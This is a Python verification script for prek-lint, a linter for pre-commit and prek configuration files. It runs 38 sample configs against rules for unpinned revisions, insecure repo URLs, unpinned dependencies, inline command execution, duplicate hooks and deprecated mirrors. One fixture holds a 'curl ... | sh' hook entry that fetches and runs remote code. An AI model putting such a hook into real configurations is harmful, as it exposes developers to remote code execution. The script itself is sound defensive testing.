#!/usr/bin/env python3
"""Reproducible 38-scenario wild corpus verification for prek-lint."""
from __future__ import annotations

import json
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))

from prek_lint import audit_config_text, findings_to_sarif  # noqa: E402

SHA40 = "0123456789abcdef0123456789abcdef01234567"
SHA64 = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"

SCENARIOS: list[tuple[str, str, str, set[str], bool]] = [
    ("yaml-clean-sha40", ".pre-commit-config.yaml", f"repos:\n  - repo: https://github.com/astral-sh/ruff-pre-commit\n    rev: {SHA40}\n    hooks:\n      - id: ruff\n", set(), True),
    ("yaml-clean-sha64", ".pre-commit-config.yaml", f"repos:\n  - repo: https://github.com/astral-sh/ruff-pre-commit\n    rev: {SHA64}\n    hooks:\n      - id: ruff\n", set(), True),
    ("yaml-tag-rev-error", ".pre-commit-config.yaml", "repos:\n  - repo: https://github.com/pre-commit/pre-commit-hooks\n    rev: v5.0.0\n    hooks:\n      - id: end-of-file-fixer\n", {"PKL001"}, True),
    ("yaml-tag-rev-warning", ".pre-commit-config.yaml", "repos:\n  - repo: https://github.com/pre-commit/pre-commit-hooks\n    rev: v5.0.0\n    hooks:\n      - id: end-of-file-fixer\n", {"PKL001"}, False),
    ("yaml-branch-main", ".pre-commit-config.yaml", "repos:\n  - repo: https://github.com/org/repo\n    rev: main\n    hooks:\n      - id: check\n", {"PKL001"}, True),
    ("yaml-head-rev", ".pre-commit-config.yaml", "repos:\n  - repo: https://github.com/org/repo\n    rev: HEAD\n    hooks:\n      - id: check\n", {"PKL001"}, True),
    ("yaml-missing-rev", ".pre-commit-config.yaml", "repos:\n  - repo: https://github.com/org/repo\n    hooks:\n      - id: check\n", {"PKL001"}, True),
    ("yaml-short-sha", ".pre-commit-config.yaml", "repos:\n  - repo: https://github.com/org/repo\n    rev: 0123456789abcdef\n    hooks:\n      - id: check\n", {"PKL001"}, True),
    ("yaml-http-repo", ".pre-commit-config.yaml", f"repos:\n  - repo: http://github.com/org/repo\n    rev: {SHA40}\n    hooks:\n      - id: check\n", {"PKL002"}, True),
    ("yaml-git-proto-repo", ".pre-commit-config.yaml", f"repos:\n  - repo: git://github.com/org/repo.git\n    rev: {SHA40}\n    hooks:\n      - id: check\n", {"PKL002"}, True),
    ("yaml-local-clean", ".pre-commit-config.yaml", "repos:\n  - repo: local\n    hooks:\n      - id: pytest\n        entry: pytest -q\n        language: system\n", set(), True),
    ("yaml-meta-clean", ".pre-commit-config.yaml", "repos:\n  - repo: meta\n    hooks:\n      - id: check-hooks-apply\n", set(), True),
    ("yaml-builtin-clean", ".pre-commit-config.yaml", "repos:\n  - repo: builtin\n    hooks:\n      - id: trailing-whitespace\n", set(), True),
    ("yaml-unpinned-inline-dep", ".pre-commit-config.yaml", f"repos:\n  - repo: https://github.com/org/repo\n    rev: {SHA40}\n    hooks:\n      - id: lint\n        additional_dependencies: [ruff, mypy]\n", {"PKL003"}, True),
    ("yaml-quoted-comma-dep", ".pre-commit-config.yaml", f"repos:\n  - repo: https://github.com/org/repo\n    rev: {SHA40}\n    hooks:\n      - id: lint\n        additional_dependencies: [\"pkg>=1.0,<2.0\", \"types-pyyaml==6.0.12\"]\n", {"PKL003"}, True),
    ("yaml-empty-eq-dep", ".pre-commit-config.yaml", f"repos:\n  - repo: https://github.com/org/repo\n    rev: {SHA40}\n    hooks:\n      - id: lint\n        additional_dependencies: [\"pkg==\"]\n", {"PKL003"}, True),
    ("yaml-wildcard-dep", ".pre-commit-config.yaml", f"repos:\n  - repo: https://github.com/org/repo\n    rev: {SHA40}\n    hooks:\n      - id: lint\n        additional_dependencies:\n          - pydantic==2.*\n", {"PKL003"}, True),
    ("yaml-pinned-npm-dep", ".pre-commit-config.yaml", f"repos:\n  - repo: https://github.com/org/repo\n    rev: {SHA40}\n    hooks:\n      - id: eslint\n        additional_dependencies: [\"eslint@9.18.0\"]\n", set(), True),
    ("yaml-pinned-git-sha-dep", ".pre-commit-config.yaml", f"repos:\n  - repo: https://github.com/org/repo\n    rev: {SHA40}\n    hooks:\n      - id: tool\n        additional_dependencies: [\"git+https://github.com/org/tool@abcdef123456\"]\n", set(), True),
    ("yaml-unpinned-git-branch-dep", ".pre-commit-config.yaml", f"repos:\n  - repo: https://github.com/org/repo\n    rev: {SHA40}\n    hooks:\n      - id: tool\n        additional_dependencies: [\"git+https://github.com/org/tool@main\"]\n", {"PKL003"}, True),
    ("yaml-bash-c-rce", ".pre-commit-config.yaml", "repos:\n  - repo: local\n    hooks:\n      - id: h\n        entry: bash -c \"echo hi\"\n", {"PKL004"}, True),
    ("yaml-python-c-rce", ".pre-commit-config.yaml", "repos:\n  - repo: local\n    hooks:\n      - id: h\n        entry: python3 -c \"import os\"\n", {"PKL004"}, True),
    ("yaml-node-e-rce", ".pre-commit-config.yaml", "repos:\n  - repo: local\n    hooks:\n      - id: h\n        entry: node -e \"process.exit(0)\"\n", {"PKL004"}, True),
    ("yaml-perl-e-rce", ".pre-commit-config.yaml", "repos:\n  - repo: local\n    hooks:\n      - id: h\n        entry: perl -e \"print 1\"\n", {"PKL004"}, True),
    ("yaml-ruby-e-rce", ".pre-commit-config.yaml", "repos:\n  - repo: local\n    hooks:\n      - id: h\n        entry: ruby -e \"puts 1\"\n", {"PKL004"}, True),
    ("yaml-pwsh-c-rce", ".pre-commit-config.yaml", "repos:\n  - repo: local\n    hooks:\n      - id: h\n        entry: pwsh -c \"Write-Host 1\"\n", {"PKL004"}, True),
    ("yaml-curl-pipe-rce", ".pre-commit-config.yaml", "repos:\n  - repo: local\n    hooks:\n      - id: h\n        entry: curl -sSf https://example.com/a.sh | sh\n", {"PKL004"}, True),
    ("yaml-dup-hook-same-repo", ".pre-commit-config.yaml", f"repos:\n  - repo: https://github.com/org/repo\n    rev: {SHA40}\n    hooks:\n      - id: lint\n      - id: lint\n", {"PKL005"}, True),
    ("yaml-dup-hook-aliased-ok", ".pre-commit-config.yaml", f"repos:\n  - repo: https://github.com/org/repo\n    rev: {SHA40}\n    hooks:\n      - id: lint\n        alias: lint-src\n      - id: lint\n        alias: lint-tests\n", set(), True),
    ("yaml-dup-hook-diff-repos-ok", ".pre-commit-config.yaml", f"repos:\n  - repo: https://github.com/org/a\n    rev: {SHA40}\n    hooks:\n      - id: lint\n  - repo: https://github.com/org/b\n    rev: {SHA40}\n    hooks:\n      - id: lint\n", set(), True),
    ("yaml-deprecated-isort", ".pre-commit-config.yaml", f"repos:\n  - repo: https://github.com/pre-commit/mirrors-isort\n    rev: {SHA40}\n    hooks:\n      - id: isort\n", {"PKL006"}, True),
    ("yaml-deprecated-autopep8", ".pre-commit-config.yaml", f"repos:\n  - repo: https://github.com/pre-commit/mirrors-autopep8\n    rev: {SHA40}\n    hooks:\n      - id: autopep8\n", {"PKL006"}, True),
    ("yaml-deprecated-jshint", ".pre-commit-config.yaml", f"repos:\n  - repo: https://github.com/pre-commit/mirrors-jshint\n    rev: {SHA40}\n    hooks:\n      - id: jshint\n", {"PKL006"}, True),
    ("yaml-rev-after-hooks", ".pre-commit-config.yaml", f"repos:\n  - repo: https://github.com/astral-sh/ruff-pre-commit\n    hooks:\n      - id: ruff\n    rev: {SHA40}\n", set(), True),
    ("yaml-empty-comment-only", ".pre-commit-config.yaml", "# only comments\n\n# nothing else\n", set(), True),
    ("toml-clean-sha40", "prek.toml", f'[[repos]]\nrepo = "https://github.com/astral-sh/ruff-pre-commit"\nrev = "{SHA40}"\n\n[[repos.hooks]]\nid = "ruff"\nadditional_dependencies = ["mypy==1.15.0"]\n', set(), True),
    ("toml-tag-and-unpinned", "prek.toml", '[[repos]]\nrepo = "https://github.com/pre-commit/pre-commit-hooks"\nrev = "v5.0.0"\n\n[[repos.hooks]]\nid = "check-yaml"\nadditional_dependencies = ["pyyaml"]\n', {"PKL001", "PKL003"}, True),
    ("toml-comment-collision-lines", "prek.toml", '[[repos]]\nrepo = "https://github.com/org/a"\nrev = "v1.0" # old v1.0\n\n[[repos.hooks]]\nid = "lint" # lint\n', {"PKL001"}, True),
]


def main() -> int:
    passed = 0
    for name, fname, body, expected_rules, require_sha in SCENARIOS:
        findings = audit_config_text(body, file_path=fname, require_sha=require_sha)
        got = {f.rule_id for f in findings}
        if got != expected_rules:
            print(f"FAIL {name}: expected {sorted(expected_rules)}, got {sorted(got)}", file=sys.stderr)
            return 1
        sarif = findings_to_sarif(findings)
        assert sarif["version"] == "2.1.0"
        assert len(sarif["runs"][0]["results"]) == len(findings)
        passed += 1
    print(json.dumps({"corpus": "prek-lint", "scenarios": len(SCENARIOS), "passed": passed}, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
